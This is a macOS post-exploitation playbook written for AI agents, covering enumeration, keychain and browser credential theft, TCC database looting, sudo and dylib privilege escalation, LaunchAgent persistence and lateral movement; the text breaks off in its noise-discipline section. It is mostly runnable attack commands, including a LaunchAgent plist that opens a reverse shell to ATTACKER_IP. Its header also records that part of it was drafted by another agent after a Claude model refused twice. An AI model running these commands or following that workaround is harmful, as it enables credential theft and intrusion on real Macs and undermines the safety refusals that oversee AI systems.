---
technology: macOS post-exploitation surface
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: post-exploitation
version: "1.2"
last-refresh: "2026-12-03"
provenance: "upstream-only (pentest-book + primary sources); zero corpus evidence by design — owner-approved new-unit wave 2026-11-13; command set and decision tree rewritten from the upstream reference; TCC facts verified against Apple's protected-resources developer documentation; CVE-2021-3156 gates verified against Apple/sudo upstream (fixed 1.9.5p2, shipped Big Sur 11.2.1), CVE-2023-32364 verified against NVD as a sandbox escape (Ventura 13.5); enrichment 2026-12-03 expanded to FastAPI-standard depth — CVE-2025-24204 verified against NVD/Apple advisory (gcore entitlement, Sequoia 15.4), CVE-2025-43530 verified against NVD (VoiceOver TCC bypass, Tahoe 26.2/Sequoia 15.7.3/Sonoma 14.8.3), CVE-2026-28910 verified against Apple advisory and Mysk research (Archive Utility sandbox/TCC bypass, Tahoe 26.4), CVE-2026-43730/CVE-2026-64710/CVE-2026-84559 verified against Apple Tahoe 26.6/26.7 security notes; dylib hijack mechanics verified against MITRE ATT&CK T1574.004 and Objective-See research; chainbreaker tool status verified against GitHub repos"
source: "six2dez/pentest-book (post-exploitation/macos.md, no license — rewritten with attribution), accessed 2026-11-13. Supplement 2026-11-19: access-level craft (keychain states, TCC row semantics, data-path/access matrix, persistence preconditions) — drafted by Hermes agent after claude-opus-4-8 [cyber] refusal x2; see supplement provenance line."
---

# macOS Post-Exploitation Methodology

**A post-exploitation field guide — v1.2 (2026-12-03)**

Companion pages: [[macos|macOS overview]] — the human introduction. Tool notes live in the separate tools vault (Vaults/tools).

---

**In scope:** macOS systems from an initial shell through posture enumeration, credential access, privilege escalation, persistence, and lateral movement. The full security stack is in play: SIP, Gatekeeper, TCC, keychain ACLs, FileVault, launchd, and the entitlement/sandbox system. Applies to macOS Sequoia (15.x), macOS Tahoe (26.x), and later; techniques note version gates where behavior diverges.

**Out of scope:** iOS, iPadOS, and tvOS — nothing in this document applies to mobile Apple platforms. Pre-access exploitation (phishing delivery, initial access vectors) is out of scope; this methodology begins at "you have a shell."

**Audience:** red teamers and penetration testers operating under written authorization. Everything here assumes you have explicit permission, your rules of engagement define acceptable scope, and you avoid destructive or high-volume actions unless explicitly permitted and monitored. Every technique below is single-action, evidence-oriented, and designed to minimize user-visible prompts. The method assumes nothing about which consent layer binds you — Phase 0 measures that before any technique is chosen.

---

## 1. The macOS security model in one page

macOS layers security controls that each gate a *different* thing, and none of them gate everything. Post-exploitation is the discipline of measuring which layer constrains your shell, then choosing technique accordingly:

- **SIP protects the system, not you.** System Integrity Protection locks Apple-signed paths, system volumes, and unsigned kexts. It does not protect user data, user-space code, or launchd persistence in user-writable directories. A finding "SIP was bypassed" that is really "malicious LaunchAgent ran" is not an SIP finding.
- **Gatekeeper gates first execution.** Downloaded code with the `com.apple.quarantine` xattr gets assessed against notarization and signing — once. After first run, the assessment is recorded and not repeated. Locally created or already-executed code never triggers it.
- **TCC gates user data behind per-app consent.** Desktop, Documents, Downloads, mail, photos, camera, microphone, screen recording, accessibility — each behind a prompt. Grants live in a SQLite database, are inherited by child processes, and are the single richest recon artifact on a Mac.
- **The keychain concentrates credentials.** ACLs are per-item, not per-chain. A process already in an item's ACL reads it silently; everything else triggers a GUI prompt — each prompt is a user-visible event and an engagement clock.
- **FileVault encrypts at rest.** Transparent after boot — post-exploitation on a running system is unaffected.

The single most productive sentence in this methodology: **measure the consent posture before choosing technique.** A shell with no FDA hits TCC walls on the juiciest data; the same shell where the user already granted the terminal Full Disk Access loots everything with Unix commands you already know.

### Where the money is (triage priority)

| Priority | Class | Typical macOS shape | Typical assessment severity |
|---|---|---|---|
| 1 | FDA inheritance chain | Terminal/IDE/script runner with Full Disk Access — every child process inherits it; all TCC-protected data (Messages, Notes, Safari, telemetry) exposed | Critical |
| 2 | Credential exposure via keychain | ACLs granting access to untrusted processes; Chrome Safe Storage key readable → browser passwords and cookies fall | High–Critical |
| 3 | NOPASSWD sudo entries | Broad NOPASSWD wildcard or GTFOBins-eligible binaries in sudoers → instant root | Critical |
| 4 | Writable privileged launchd plists | Root-run LaunchDaemon plist or its target binary writable by non-root user → privilege escalation + persistence in one finding | Critical |
| 5 | Custom SUID/SGID binaries | Non-stock setuid binary under `/Applications` or `/usr/local` — anything outside Apple's stock SUID set | High |
| 6 | Dylib hijacking into granted apps | Missing weak-linked or `@rpath` dylib for an app with TCC grants or elevated entitlements → code execution in a privileged context | High |
| 7 | TCC over-granting to third-party apps | Third-party apps with FDA, Accessibility, or Screen Capture grants that shouldn't have them — each is a pivot target | High |
| 8 | Unprotected dotfile credentials | SSH keys, `~/.aws/credentials`, `~/.kube/config`, shell history — readable without TCC or keychain gates | Medium–High |
| 9 | Lateral services enabled without need | VNC/ARD/Remote Apple Events enabled with weak or default authentication | Medium–High |
| 10 | Missing endpoint controls | SIP disabled, Gatekeeper off, FileVault off, no MDM enrollment | Medium |

Phases 0–2 measure and loot; Phases 3–4 escalate and persist; Phase 5 moves laterally. Work them in order on a fresh engagement.

---

## Phase 0 — Posture enumeration

Goal: measure the four state variables every later decision hangs on — SIP, TCC grants, privilege level, and MDM — before touching anything protected.

### 0.1 Core posture battery

Run the battery, in this order, and record the four state variables every later decision hangs on:

```bash
csrutil status                          # → SIP enabled?
spctl --status                          # → Gatekeeper assessments?
fdesetup status                         # → FileVault on?
profiles -P                             # → MDM enrolled?
sw_vers                                 # → macOS build (CVE floors)
id; groups                              # → admin membership
sudo -n true 2>/dev/null && echo cached # → usable sudo timestamp?
```

Expected outputs that change your plan:
- `csrutil status` → `"System Integrity Protection status: enabled."` — plan around it; dylib interposition and system-file tampering are closed.
- `csrutil status` → `"...disabled."` — dylib interposition and system-file tampering enter scope.
- `fdesetup status` → `"FileVault is On."` — disk encryption is transparent at runtime; irrelevant to post-exploitation on a live session.
- `profiles -P` → non-empty output listing MDM profiles — assume remediation can be pushed mid-engagement; prioritize time-sensitive looting over slow persistence.
- `id` shows group `admin` + `sudo -n true` succeeds → skip local privesc; the session is already root-adjacent.

### 0.2 Version and patch-level hints

macOS does not stamp its version into most outputs. `sw_vers` gives the build; map it against Apple's security release notes for CVE gates:

```bash
sw_vers -productVersion                 # → e.g., 15.7.2 (Sequoia) or 26.4 (Tahoe)
sw_vers -buildVersion                   # → e.g., 24H1073
system_profiler SPSoftwareDataType      # → full OS + kernel version
/usr/libexec/ApplicationFirewall/socketfilterfw --getglobalstate  # → firewall on/off
```

The build version is the definitive CVE floor — see Phase 7 for the version-gated CVE table.

### 0.3 First 10 minutes checklist

```bash
# Who is logged in, who has been?
who; last -20

# What is launchd running?
launchctl list | head -40

# What security tools are present?
ls /Library/Extensions/ /Library/SystemExtensions/ 2>/dev/null
ps aux | grep -iE 'sentinel|crowdstrike|falcon|jamf|kandji|mosyle|carbon|cylance|sophos' \
  | grep -v grep

# XProtect data version
defaults read /System/Library/CoreServices/XProtect.bundle/Contents/Resources/XProtect.meta.plist 2>/dev/null
```

Decision points:
- SIP **disabled** → dylib interposition and system-file tampering enter scope; SIP **enabled** → plan around it (hijack routes instead).
- MDM enrolled → assume remediation can be pushed mid-engagement; prioritize time-sensitive looting over slow persistence.
- Admin user + cached sudo → skip local privesc; the session is already root-adjacent.
- Security product present → adapt tool choices (SwiftBelt over shell-outs; in-memory over on-disk).

---

## Phase 1 — Credential access

Goal: build a service-by-service credential inventory. Keychain first, quietly — prompt-triggering reads are a last resort because each prompt is a user-visible event.

### 1.1 Keychain — silent reads first

Three distinct access states, three distinct payoffs — know which one you are in before running anything (supplement S1 has the full reference):

| State | Test | What it yields | What it never yields |
|---|---|---|---|
| Entitled reads | `security find-generic-password -s <svc> -w` returns without prompt | Items whose ACL already lists your binary (often the app you rode in on) | Everything else — this is per-item, not per-chain |
| Unlocked login keychain, interactive session | `security list-keychains`; reads that trigger the GUI prompt | Anything the user clicks Allow on (each prompt = user-visible event — engagement clock) | Non-interactive dumps; a locked chain fails `dump-keychain -d` by design |
| Offline copy | `cp ~/Library/Keychains/login.keychain-db .` | Chainbreaker decrypts items with the user's password (credential-recovery rules govern this) | iCloud Keychain items — end-to-end encrypted, not in the local chain in plaintext |

Attempt only what will not prompt:

```bash
# 1. Enumerate keychain inventory (names and services — no secrets, no prompts)
security list-keychains
security dump-keychain login.keychain-db 2>/dev/null | grep -E '(svce|srvr|acct)' | head -40

# 2. Silent reads for services discovered in history and configs
security find-internet-password -s example.com -w 2>/dev/null
security find-generic-password -s "com.example.service" -w 2>/dev/null

# 3. Chrome Safe Storage key (the master key to browser credential databases)
security find-generic-password -a "Chrome" -w 2>/dev/null
```

If step 3 returns a value, proceed immediately to 1.2 — the browser credential databases are now decryptable. Copy `login.keychain-db` and System keychain material offline for chainbreaker (needs the user's password — pursue only with the engagement's credential-recovery rules).

### 1.2 Browser credential chain

Chrome/Firefox Safe Storage items live in the login keychain, which is why step 1 unlocks this step: browser `Login Data`/`Cookies` databases are AES-sealed with a key that `find-generic-password -a Chrome -w` hands you on entitled or unlocked chains.

```bash
# Chrome credential locations (per-profile)
ls ~/Library/Application\ Support/Google/Chrome/*/Login\ Data 2>/dev/null
ls ~/Library/Application\ Support/Google/Chrome/*/Cookies 2>/dev/null
ls ~/Library/Application\ Support/Google/Chrome/*/History 2>/dev/null

# Firefox (key4.db holds the master key; logins.json holds encrypted creds)
ls ~/Library/Application\ Support/Firefox/Profiles/*/key4.db 2>/dev/null
ls ~/Library/Application\ Support/Firefox/Profiles/*/logins.json 2>/dev/null

# Safari (cookies + history; passwords stay in keychain)
ls ~/Library/Safari/Cookies/ ~/Library/Safari/History.db 2>/dev/null
```

Safari cookies are stored unencrypted within protected application containers — they require FDA to access on current builds, but once you have FDA they are plain SQLite. Chrome databases, by contrast, are encrypted with the keychain-stored Safe Storage key. Copy databases before reading — never open them live (lock contention and access-time stamps are both evidence hygiene problems).

### 1.3 Non-keychain credential sweep

The classics never need TCC or keychain gates — collect these first:

```bash
# SSH material
ls -la ~/.ssh/
cat ~/.ssh/config 2>/dev/null
cat ~/.ssh/known_hosts 2>/dev/null    # map of where this user connects

# Cloud CLI configs
cat ~/.aws/credentials 2>/dev/null
cat ~/.aws/config 2>/dev/null
cat ~/.kube/config 2>/dev/null
cat ~/.azure/accessTokens.json 2>/dev/null

# Shell history (tokens, passwords in command lines)
cat ~/.zsh_history 2>/dev/null | tail -200
cat ~/.bash_history 2>/dev/null | tail -200

# Application preferences leaking endpoints and tokens
defaults read 2>/dev/null | grep -iE '(token|key|secret|password|endpoint|api)' | head -30

# Environment variables in running processes
ps eww -o command 2>/dev/null | grep -iE '(TOKEN|KEY|SECRET|PASSWORD)' | head -10
```

Expected output: a service-by-service credential inventory. Prompt-triggering reads (`security dump-keychain -d`) are a last resort — each prompt is a user-visible event.

### 1.4 Code pairs — keychain access control

```bash
# VULNERABLE — keychain item ACL set to allow any application
# (observed when developers use security add-generic-password without -T restriction)
security add-generic-password -a "deploy" -s "prod-api-key" -w "s3cr3t" \
  -T ""    # empty trusted-app list = allow ALL applications to read silently

# SECURE — keychain item ACL restricts to specific binary
security add-generic-password -a "deploy" -s "prod-api-key" -w "s3cr3t" \
  -T /Applications/DeployTool.app/Contents/MacOS/DeployTool
```

The finding: `security dump-keychain login.keychain-db` output showing items with no application access restrictions (look for `<array/>` in ACL entries, meaning "any app can read"). A single item with an unrestricted ACL holding a production credential is a High finding.

### 1.5 Version-gated keychain extraction

On macOS Sequoia < 15.4, the keychain master key is extractable without the user's password via CVE-2025-24204:

```bash
# Check if gcore still carries the over-privileged entitlement
codesign -d --entitlements - /usr/bin/gcore 2>&1 | grep system-task-ports
sw_vers -productVersion
# If Sequoia < 15.4: gcore can dump securityd memory → master key recovery
# This is a Critical finding — the keychain is decryptable without credentials
```

**Evidence to capture:** the `sw_vers` output, the entitlement dump confirming `com.apple.system-task-ports.read` is present, and the fact that `securityd` memory is dumpable. Do not dump and store actual keychain secrets beyond what the PoC requires.

---

## Phase 2 — TCC interrogation

Goal: map which applications hold which TCC grants, and identify the pivot — the FDA-holding process whose child process you can become.

### 2.1 Read the databases

```bash
# System-wide TCC database (requires root or FDA)
sqlite3 "/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT service, client, auth_value FROM access" 2>&1

# Per-user TCC database
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT service, client, auth_value FROM access" 2>&1
```

Read failures tell you the state: permission denied on the system DB from a non-root shell is the normal TCC wall; successful reads mean you are root or riding a Full Disk Access parent. On failure to read *as root*: the system TCC.db is itself FDA-protected on current builds — root without FDA reads nothing, which is the point of the design; the finding is "FDA-gated," not "denied."

### 2.2 Interpret the rows

Supplement S2 has the full column semantics. The critical fields:

- `auth_value`: `0` denied, `2` allowed, `3` limited (macOS Sequoia's finer-grained prompts surface here).
- `auth_reason`: `1` (user consent), `2` (user set via System Settings), `3` (MDM/`tccutil`-forced), `4` (entitlement-satisfied). Reason 3 rows are MDM policy, not user sloppiness — report them differently.

Services worth grepping first, in order of attacker value:

```bash
# FDA holders — every one is a loot pivot
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client FROM access WHERE service='kTCCServiceSystemPolicyAllFiles' AND auth_value=2" 2>/dev/null

# Accessibility holders — synthetic-input pivot (keylogging, UI manipulation)
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client FROM access WHERE service='kTCCServiceAccessibility' AND auth_value=2" 2>/dev/null

# Screen Capture holders — screenshot-based exfiltration
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client FROM access WHERE service='kTCCServiceScreenCapture' AND auth_value=2" 2>/dev/null
```

Also check `kTCCServiceMicrophone`, `kTCCServiceCamera` (sensitive-collection compliance), and `kTCCServiceSystemPolicyAppBundles` (read of other apps' containers).

### 2.3 FDA pivot — the workhorse technique

Decision tree per [[macos]]: an FDA-holding terminal/IDE in the `access` table → run the loot phase as its child; otherwise enumerate entitlement-bearing helpers and the app-sandbox surface.

An FDA-holding terminal, IDE, or script runner in the `access` table → run the loot phase as its child. This is the everyday "bypass" — no bug required; grants follow the responsible-process chain:

```bash
# If Terminal.app or iTerm2 holds FDA, every command you run inherits it.
# Verify by attempting to read a TCC-protected database:
sqlite3 ~/Library/Messages/chat.db "SELECT COUNT(*) FROM message" 2>&1
# → row count = you are running under an FDA-holding parent
# → "operation not permitted" = you are not; find the FDA-holding app and ride it

# If an FDA-holding app accepts AppleScript:
osascript -e 'do shell script "cat ~/Library/Messages/chat.db > /tmp/msg.db"'
```

Once FDA-verified, loot in this order (supplement S3 has the full path table): user-dotfiles first (cheapest, no DB locking), then keychain-adjacent browser DBs, then the FDA databases last (copy, don't open live).

### 2.4 TCC bypass classes (honest taxonomy)

Distinguish sandbox escapes from TCC issues before citing any CVE — secondary sources conflate them (the CVE-2023-32364 trap note in the overview is the worked example).

**Bypass classes:**

- **Inheritance / responsible process.** Grants follow the responsible-process chain. Finding an already-FDA'd launcher (terminal, IDE, script runner) is the everyday bypass — no bug required. This is a *configuration finding*, not a vulnerability.
- **Permission laundering through entitled binaries.** System binaries ship with their own TCC grants and entitlements; a flow that gets an entitled helper to touch the protected path on your behalf launders the access. This class is where most real TCC CVEs live — CVE-2025-43530 (VoiceOver's trusted service accepting arbitrary AppleScript, fixed Tahoe 26.2) is the recent example.
- **Symlink/race abuse.** TCC checks the path semantics the dialog promised; classic escapes point an allowed accessor at a link or race a rename so the check and the open disagree. This is the mechanism family behind the recurring CVE stream — each fixed instance closes one path, the class survives.
- **Sandbox/TCC boundary confusion.** Bugs that break the *app sandbox* frequently get described as "TCC bypasses" in secondary sources. CVE-2026-28910 (Archive Utility's unrestricted filesystem access, fixed Tahoe 26.4) straddled both boundaries — it bypassed both the App Sandbox and TCC. Report which control your finding actually defeats.

For every TCC finding, name which class it belongs to. "FDA inheritance through iTerm2" is a configuration issue, not a vulnerability; "VoiceOver AppleScript injection" is a vulnerability in an entitled helper.

### 2.5 High-value data locations

Supplement S3 has the full table. The executive version:

| Path | Contains | Requires |
|---|---|---|
| `~/Library/Messages/chat.db` | Full iMessage/SMS history | FDA |
| `~/Library/Notes/NoteStore.sqlite` | Notes (body zipped in `ZDATA`) | FDA |
| `~/Library/Application Support/Knowledge/knowledgeC.db` | Device-usage telemetry (activity timeline) | FDA |
| `~/Library/Application Support/Google/Chrome/<Profile>/` | `Login Data`, `Cookies`, `History` | keychain Safe Storage item (1.1) |
| `~/Library/Safari/` | Cookies, History (passwords stay in keychain) | FDA on current builds |
| `~/.ssh/`, `~/.aws/credentials`, `~/.kube/config`, `~/.zsh_history` | The classics | plain user read — collect first |

Collection order when FDA exists: user-dotfiles first (cheapest, no DB locking), then keychain-adjacent browser DBs, then the FDA databases last (copy, don't open live — sqlite lock contention and access-time stamps are both evidence hygiene problems).

---

## Phase 3 — Privilege escalation

Goal: from user to root (or from non-admin to admin), cheapest first. Each technique notes its preconditions and expected outputs.

### 3.1 sudo and NOPASSWD

In priority order, cheapest first:

```bash
# Check sudoers for current user
sudo -l 2>/dev/null

# Expected secure output:
# User alice may run the following commands on this host:
#     (ALL) ALL  ← requires password, not a finding by itself

# Finding signals:
# (ALL) NOPASSWD: ALL                    ← game over, instant root
# (ALL) NOPASSWD: /usr/bin/vim           ← GTFOBins escalation
# (ALL) NOPASSWD: /usr/bin/python3       ← direct interpreter, instant root
```

NOPASSWD or GTFOBins-style allowed binaries end the phase:

```bash
# Example: vim with NOPASSWD
sudo vim -c ':!bash'

# Example: python3 with NOPASSWD
sudo python3 -c 'import os; os.execvp("/bin/bash", ["/bin/bash"])'

# Example: less/more with NOPASSWD
sudo less /etc/hosts    # then type !bash
```

```
# VULNERABLE — broad NOPASSWD entry in sudoers
admin ALL=(ALL) NOPASSWD: ALL

# SECURE — scoped to the specific command needed, no shell escapes
admin ALL=(ALL) NOPASSWD: /usr/bin/softwareupdate --install --all
```

### 3.2 SUID/SGID hunting

```bash
# Find all SUID binaries
find / -perm -4000 -type f 2>/dev/null | sort > /tmp/suid_found.txt

# Also check under /Applications (custom SUID binaries hide here)
find /Applications -perm -4000 -type f 2>/dev/null

# Stock macOS ships a short SUID list; anything non-stock is a target:
# Expected stock: /usr/bin/sudo, /usr/bin/su, /usr/bin/newgrp,
# /usr/sbin/traceroute, /usr/bin/at
# Anything else warrants investigation
```

Diff against the same build's stock SUID set; hunt custom SUID under `/Applications` too. Comparative diff against a clean install of the same build catches planted or replaced binaries. Any non-stock SUID binary warrants investigation — read it with `otool -L` and `strings` to understand what it does and what libraries it loads.

### 3.3 Version-gated exploits

Map `sw_vers` output against known CVE floors:

```bash
sw_vers -productVersion
```

- **CVE-2021-3156** (Baron Samedit): sudo heap overflow; affects sudo 1.8.2–1.8.31p2 and 1.9.0–1.9.5p1. Fixed upstream in 1.9.5p2; Apple shipped the fix in Big Sur 11.2.1 and the contemporaneous Catalina/Mojave security updates. On macOS the trigger requires the sudoedit symlink arrangement — PoCs written for Linux need that adjustment. Ancient installs still in engagement fleets make it worth one attempt.
- **CVE-2025-24204** (gcore entitlement): on Sequoia < 15.4, `gcore` carries `com.apple.system-task-ports.read`, letting any local user dump `securityd` memory and recover the login keychain master key without the user's password. CVSS 9.8.
- **CVE-2026-43730** (AVEVideoEncoder): app can execute arbitrary code with kernel privileges. Fixed Tahoe 26.6. Kernel-level — requires explicit authorization before attempting.
- **CVE-2026-64710** (CUPS injection): malicious app can gain root privileges. Fixed Tahoe 26.6.
- **CVE-2026-84559** (CoreServices): app can gain root privileges. Fixed Tahoe 26.7.

For kernel-level escalation CVEs, confirm explicit authorization before attempting — these affect system stability and are outside most engagement rules of engagement.

### 3.4 launchd plist hijacking

Writable launchd plists and their target binaries — this finding doubles as persistence:

```bash
# Find writable plists in privileged directories
find /Library/LaunchAgents /Library/LaunchDaemons -writable 2>/dev/null

# For each plist found, check if its target binary is also writable
for plist in $(find /Library/LaunchDaemons -name "*.plist" 2>/dev/null); do
  target=$(/usr/libexec/PlistBuddy -c "Print :ProgramArguments:0" "$plist" 2>/dev/null)
  if [ -n "$target" ] && [ -w "$target" ]; then
    echo "[!] Writable daemon binary: $target (from $plist)"
  fi
done
```

```bash
# VULNERABLE — root LaunchDaemon pointing at a user-writable binary
# /Library/LaunchDaemons/com.corp.helper.plist
#   ProgramArguments → /usr/local/bin/helper
#   where /usr/local/bin/helper is writable by the admin group (775)

# SECURE — binary owned by root with restrictive permissions, signed
# Binary at /Library/PrivilegedHelperTools/com.corp.helper
# Permissions: root:wheel 755, signed with a valid developer certificate
```

The finding: a root-run plist referencing a writable binary is privilege escalation *and* persistence — one finding, two impacts.

### 3.5 Dylib hijacking walkthrough

Apps loading weak-linked or missing dylibs will load a dylib you plant in the resolved path. `DYLD_INSERT_LIBRARIES` interposition, by contrast, is closed for hardened-runtime/SIP-protected binaries — the hijack route (letting the app load your library itself) survives because it needs no environment manipulation.

```bash
# Step 1: Enumerate load commands for target application
otool -L /Applications/TargetApp.app/Contents/MacOS/TargetApp

# Step 2: Find weak-linked libraries (optional at load time — the hijack candidates)
otool -l /Applications/TargetApp.app/Contents/MacOS/TargetApp | \
  grep -A2 LC_LOAD_WEAK_DYLIB

# Step 3: Find @rpath-resolved libraries and the rpath search list
otool -l /Applications/TargetApp.app/Contents/MacOS/TargetApp | \
  grep -A2 -E '(LC_RPATH|LC_LOAD_DYLIB)'

# Step 4: Check if any rpath directory is writable
# The loader searches each LC_RPATH entry in order and loads the
# first matching dylib it finds — a writable directory earlier
# in the search order is the hijack point
```

The candidate: a dependency's search location is writable by your user, *and* the target app holds TCC grants or elevated entitlements that your code would inherit. Priority targets: apps with FDA, Accessibility, or Screen Capture grants (from Phase 2's TCC inventory).

For the dylib payload itself: compile a re-exporting proxy that loads the legitimate library and runs your code alongside it, so the host app doesn't crash:

```bash
# Minimal proxy dylib (conceptual — adapt to the target's exports)
# gcc -dynamiclib -o hijacked.dylib proxy.c \
#   -Wl,-reexport_library,/path/to/real/library.dylib
```

Wardle's research (Objective-See, DEF CON 34) confirms this class remains exploitable on current macOS, though the attack surface has shrunk due to Hardened Runtime, library validation, and notarization requirements.

### 3.6 Coverage matrix

| Test | Method | Expected (secure) | Signal |
|---|---|---|---|
| sudo NOPASSWD | `sudo -l` | password required for all | NOPASSWD entries = finding |
| GTFOBins escalation | attempt `sudo <binary>` with shell escape | no exploitable binaries in sudoers | shell obtained = escalation |
| Custom SUID | `find / -perm -4000` diff vs stock | only Apple stock SUID binaries | non-stock SUID = investigate |
| Writable daemon plist | `find /Library/LaunchDaemons -writable` | none writable by current user | writable plist = escalation + persistence |
| Writable daemon binary | check ProgramArguments targets | binaries owned root:wheel 755 | writable binary = escalation |
| Dylib hijack | `otool -l` + rpath writability check | all rpaths in protected directories | writable rpath + TCC-holding app = escalation |
| gcore entitlement | `codesign -d --entitlements - /usr/bin/gcore` + version check | Sequoia ≥ 15.4 | vulnerable version = keychain extraction |
| Baron Samedit | `sw_vers` vs CVE-2021-3156 floor | ≥ Big Sur 11.2.1 | vulnerable version + sudoedit symlink = root |

---

## Phase 4 — Persistence

Goal: survive reboot and re-login. Select mechanism by privilege and desired visibility.

### 4.1 Mechanism selection by posture

Select by privilege and desired visibility (lowest first). Constraint to respect: match mechanism to the *consent posture* from Phase 0 — SIP-enabled hosts still run every mechanism in this list, but tampering with Apple-signed paths does not.

| Mechanism | Min privilege | User-visible? | Survives reboot | Notes |
|---|---|---|---|---|
| `~/Library/LaunchAgents/` plist | user | low (none by default) | yes | workhorse; `launchctl load` or log back in |
| `/Library/LaunchDaemons/` plist | root | low | yes | system scope; RunAtLoad honored pre-login |
| Login item (AppleScript/System Events) | user | yes (visible in Settings) | yes | noisy; trades stealth for simplicity |
| `com.apple.loginwindow` LoginHook | root | medium | yes | deprecated but still executed as root on many builds |
| Folder actions | user | low | yes | Finder-dependent; brittle headless |
| `LSUIElement` lookalike bundle | user | low | yes (if autostarted) | imitates a legit bundle-id — detection-flavored choice |
| `/etc/periodic/{daily,weekly,monthly}` | root | low | yes | legacy but honored; root cron alternative |
| cron (`crontab -e`) | user/root | low | yes | simple scheduling; less monitored than launchd |

MDM profile restrictions can kill specific rows mid-engagement (Phase 0's `profiles -P` is the early warning) — record the profile inventory before selecting.

### 4.2 LaunchAgent — the workhorse

```bash
cat > ~/Library/LaunchAgents/com.example.agent.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>Label</key><string>com.example.agent</string>
  <key>ProgramArguments</key><array><string>/bin/bash</string><string>-c</string>
    <string>bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1</string></array>
  <key>RunAtLoad</key><true/>
</dict></plist>
EOF
launchctl load ~/Library/LaunchAgents/com.example.agent.plist
```

Verification:

```bash
# Confirm the agent loaded
launchctl list | grep com.example.agent
# Expected: PID or "-" followed by exit-status and label

# Confirm it will survive reboot
launchctl print gui/$(id -u)/com.example.agent 2>/dev/null
```

### 4.3 Alternative persistence mechanisms

The alternates, roughly by observability:

**Login items via AppleScript** (GUI-visible in Settings):
```bash
osascript -e 'tell application "System Events" to make login item at end \
  with properties {path:"/path/to/payload", hidden:true}'
```

**Login/logout hooks** (deprecated, still executed, run as root):
```bash
# Requires root
sudo defaults write com.apple.loginwindow LoginHook /path/to/script
# Verify:
defaults read com.apple.loginwindow LoginHook 2>/dev/null
```

**Folder actions** (AppleScript firing on folder-content change — Finder-dependent, brittle headless).

**Application bundle disguise** — a minimal `.app` with `LSUIElement` true (no Dock presence) whose bundle identifier impersonates a legitimate one is the disguise pattern. Detection-minded operators should note launchd plists are also the *defender's* easiest audit — blend choices matter on long engagements.

**Cron and periodic scripts** (legacy but honored):
```bash
# User cron
crontab -l 2>/dev/null
# Root periodic scripts (requires root)
ls /etc/periodic/daily/ /etc/periodic/weekly/ /etc/periodic/monthly/ 2>/dev/null
```

### 4.4 Detection trade-offs and blend choices

For every persistence mechanism, evaluate: does the engagement's remaining timeline justify the detection risk?

- **LaunchAgents** are the most reliable but are actively monitored by most EDR products — Elastic's rules flag plist creation by suspicious parents (interpreters from temp directories, unsigned binaries). MITRE ATT&CK DET0429 covers both LaunchAgent and Startup Item persistence detection.
- **LoginHooks** are deprecated and therefore less monitored, but they require root.
- **Folder actions** are the stealthiest but are Finder-dependent and brittle headless.
- **Application bundles** with `LSUIElement` survive casual inspection but are trivially found by any tool that enumerates `~/Applications` or `LoginItems`.

### 4.5 Verification and cleanup commands

```bash
# Audit all persistence across categories
launchctl list 2>/dev/null | wc -l                           # running agents/daemons
ls -la ~/Library/LaunchAgents/ /Library/LaunchAgents/ /Library/LaunchDaemons/ 2>/dev/null
crontab -l 2>/dev/null                                       # user cron
sudo crontab -l 2>/dev/null                                  # root cron
defaults read com.apple.loginwindow LoginHook 2>/dev/null    # login hooks
defaults read com.apple.loginwindow LogoutHook 2>/dev/null   # logout hooks
osascript -e 'tell application "System Events" to get the name of every login item' 2>/dev/null
```

Diff `launchctl list` output before and after your persistence to confirm the implant and to ensure you can clean up completely at engagement close.

---

## Phase 5 — Lateral movement

Goal: size the Mac estate and pivot to other systems using credentials and services discovered in earlier phases.

### 5.1 Service discovery

Size the Mac estate: `5900/tcp` (VNC/Screen Sharing) and `3283/tcp` (ARD agent channel):

```bash
# Scan the authorized range for Apple-specific services
nmap -Pn -p 5900,3283,22 198.51.100.0/24 --open -oG /tmp/mac_services.txt 2>/dev/null

# Check local system's remote service status
systemsetup -getremotelogin 2>/dev/null       # SSH (Remote Login)
systemsetup -getremoteappleevents 2>/dev/null  # Remote Apple Events

# Screen Sharing / ARD status
defaults read /var/db/launchd.db/com.apple.launchd/overrides.plist \
  com.apple.screensharing 2>/dev/null
```

Record which of these are *your* persistence-of-access versus new compromise steps; only the latter need new authorization.

### 5.2 SSH pivoting

SSH where Remote Login is on (`systemsetup -getremotelogin`):

```bash
# Use credentials from Phase 1 (SSH keys from ~/.ssh/, passwords from keychain)
ssh -i ~/.ssh/id_rsa user@198.51.100.20

# If you have root and need to enable SSH for the engagement:
# sudo systemsetup -setremotelogin on
# (state-changing — requires explicit authorization per engagement rules)
```

### 5.3 Remote Apple Events

Where `systemsetup -getremoteappleevents` reports on — address targets as `eppc://user:pass@198.51.100.20` from osascript:

```bash
# Execute a command on a remote Mac via Remote Apple Events
osascript -e 'tell application "Finder" of machine "eppc://user:pass@198.51.100.20" \
  to get name of every disk'

# More invasive: run a shell command remotely
osascript -e 'tell application "Terminal" of machine "eppc://user:pass@198.51.100.20" \
  to do script "whoami"'
```

Remote Apple Events require the target to have the service enabled and the user to authenticate — but credentials from Phase 1's keychain sweep often include the user's login password.

### 5.4 VNC and ARD

`5900/tcp` (VNC/Screen Sharing) and `3283/tcp` (ARD agent channel):

```bash
# Check for ARD admin list (requires root on the local machine)
sudo dscl . -read /Groups/com.apple.access_screensharing GroupMembership 2>/dev/null

# Kickstart ARD configuration (if you have root)
/System/Library/CoreServices/RemoteManagement/ARDAgent.app/Contents/Resources/kickstart \
  -configure -allowAccessFor -allUsers -privs -all 2>/dev/null
```

Unauthenticated variants of the ARD agent have a long vulnerability history. Any open `3283/tcp` or `5900/tcp` with weak authentication is a finding.

---

## Phase 6 — Noise and scope discipline

**What NOT to do at volume, and when to stop.**

macOS endpoints are noisier than servers — users sit at them, MDM watches them, and EDR products flag shell-outs from unexpected parents. Every technique above has a volume dial; keep it at minimum:

- **Never dump the entire keychain interactively** (`security dump-keychain -d`). Each item triggers a GUI prompt. Targeted `find-generic-password` / `find-internet-password` for specific services, then stop.
